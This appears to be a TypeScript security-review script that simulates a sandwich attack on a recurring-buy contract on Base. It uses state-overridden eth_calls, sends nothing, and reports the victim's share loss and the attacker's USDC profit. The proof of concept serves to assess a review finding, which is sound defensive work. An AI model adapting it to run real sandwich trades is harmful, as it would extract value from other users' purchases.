/**
 * Measures how much a permissionless caller can take from a recurring buy by sandwiching it (QuillShield review,
 * finding 1): in one eth_call against live Base state, SandwichProbe buys `push` USDC of the index, triggers the
 * victim's `buyPlan`, then sells what it bought back. Compares the victim's shares with an untouched buy and reports
 * the attacker's USDC result. No key, no funds, nothing sent: all code and balances are state overrides.
 *
 *   forge build && bun scripts/recurring-sandwich.ts [indexAddress]
 */
import { readFileSync } from 'node:fs'
import { createPublicClient, encodeAbiParameters, formatUnits, http, keccak256, numberToHex, pad, parseAbi, type Address, type Hex } from 'viem'
import { base } from 'viem/chains'
import { BANKR, bankrApi } from '../src/lib/bankr'
import { RECURRING_ABI } from '../src/lib/recurring'

const client = createPublicClient({ chain: base, transport: http(process.env.RPC_URL || 'https://mainnet.base.org') })
const codeOf = (name: string) => (JSON.parse(readFileSync(`contracts/out/${name}.sol/${name}.json`, 'utf8')) as { deployedBytecode: { object: Hex } }).deployedBytecode.object

const RB = '0x00000000000000000000000000000000000c0de1' as Address
const PROBE = '0x00000000000000000000000000000000000c0de2' as Address
const user = '0x00000000000000000000000000000000000a11ce' as Address
const PROBE_ABI = parseAbi(['function run(address rb, uint256 planId, address index, uint256 pushUsdc) returns (uint256 victimShares, uint256 pushShares, uint256 usdcBack)'])

const indexes = await bankrApi.listIndexes()
const index = (process.argv[2] ?? indexes.find((i) => i.symbol === 'MAG7')!.address) as Address
const symbol = indexes.find((i) => i.address.toLowerCase() === index.toLowerCase())?.symbol ?? index
const now = Number((await client.getBlock()).timestamp)
const word = (n: bigint) => pad(numberToHex(n))
const map = (key: Address, slot: bigint) => keccak256(encodeAbiParameters([{ type: 'address' }, { type: 'uint256' }], [key, slot]))
const usdc = (n: number) => BigInt(Math.round(n * 1e6))

// Plan 1 in RecurringBuy's storage (layout as in scripts/recurring-simulate.ts), the user's USDC and approval, and
// the probe's USDC. USDC (FiatToken): balances at slot 9, allowances at slot 10.
function overrides(amount: bigint, push: bigint, capBps: number) {
  const planBase = BigInt(keccak256(encodeAbiParameters([{ type: 'uint256' }, { type: 'uint256' }], [1n, 0n])))
  const w0 = BigInt(user) | (BigInt(now - 60) << 160n) | (BigInt(now + 365 * 86_400) << 200n) | (BigInt(capBps) << 240n)
  const w1 = BigInt(index) | (BigInt(7 * 86_400) << 160n)
  const allowance = keccak256(encodeAbiParameters([{ type: 'address' }, { type: 'bytes32' }], [RB, map(user, 10n)]))
  return [
    { address: RB, code: codeOf('RecurringBuy'), stateDiff: [
      { slot: word(planBase), value: word(w0) }, { slot: word(planBase + 1n), value: word(w1) }, { slot: word(planBase + 2n), value: word(amount) },
    ] },
    { address: PROBE, code: codeOf('SandwichProbe') },
    { address: BANKR.usdc, stateDiff: [
      { slot: map(user, 9n), value: word(amount) }, { slot: allowance, value: word(amount) }, { slot: map(PROBE, 9n), value: word(push) },
    ] },
  ]
}

async function run(amount: bigint, push: bigint, capBps: number) {
  const { result } = await client.simulateContract({
    account: user, address: PROBE, abi: PROBE_ABI, functionName: 'run', args: [RB, 1n, index, push], stateOverride: overrides(amount, push, capBps),
  })
  return result
}

const CAP = 1_000 // the contract's maximum cost cap, so the NAV floor doesn't stop the experiment
console.log(`Sandwich on ${symbol} (${index}), cost cap ${CAP / 100}% so only the market limits the attack.\n`)
for (const victim of [100, 1_000]) {
  const amount = usdc(victim)
  const floor = await client.readContract({ address: RB, abi: RECURRING_ABI, functionName: 'navFloor', args: [index, amount, CAP], stateOverride: overrides(amount, 0n, CAP) })
  let clean: bigint
  try { [clean] = await run(amount, 0n, CAP) } catch (e) {
    console.log(`Victim buys ${victim} USDC: even the untouched buy reverts right now (${(e as Error).message.split('\n')[0].slice(0, 120)})`)
    continue
  }
  console.log(`Victim buys ${victim} USDC: ${formatUnits(clean, 18)} shares untouched (floor at 10% cap ${formatUnits(floor, 18)})`)
  for (const pushN of [1_000, 10_000, 50_000]) {
    try {
      const [shares, pushShares, back] = await run(amount, usdc(pushN), CAP)
      const lossPct = Number((clean - shares) * 1_000_000n / clean) / 10_000
      const attacker = Number(back - usdc(pushN)) / 1e6
      console.log(`  push ${pushN.toLocaleString()} USDC: victim gets ${formatUnits(shares, 18)} (${lossPct >= 0 ? '-' : '+'}${Math.abs(lossPct).toFixed(3)}%), `
        + `attacker bought ${formatUnits(pushShares, 18)} and sold for ${formatUnits(back, 6)} → net ${attacker >= 0 ? '+' : ''}${attacker.toFixed(2)} USDC`)
    } catch (e) {
      console.log(`  push ${pushN.toLocaleString()} USDC: reverts (${(e as Error).message.split('\n').find((l) => /revert|reason|Error/i.test(l))?.trim().slice(0, 140)})`)
    }
  }
}
console.log('\nNothing was sent.')
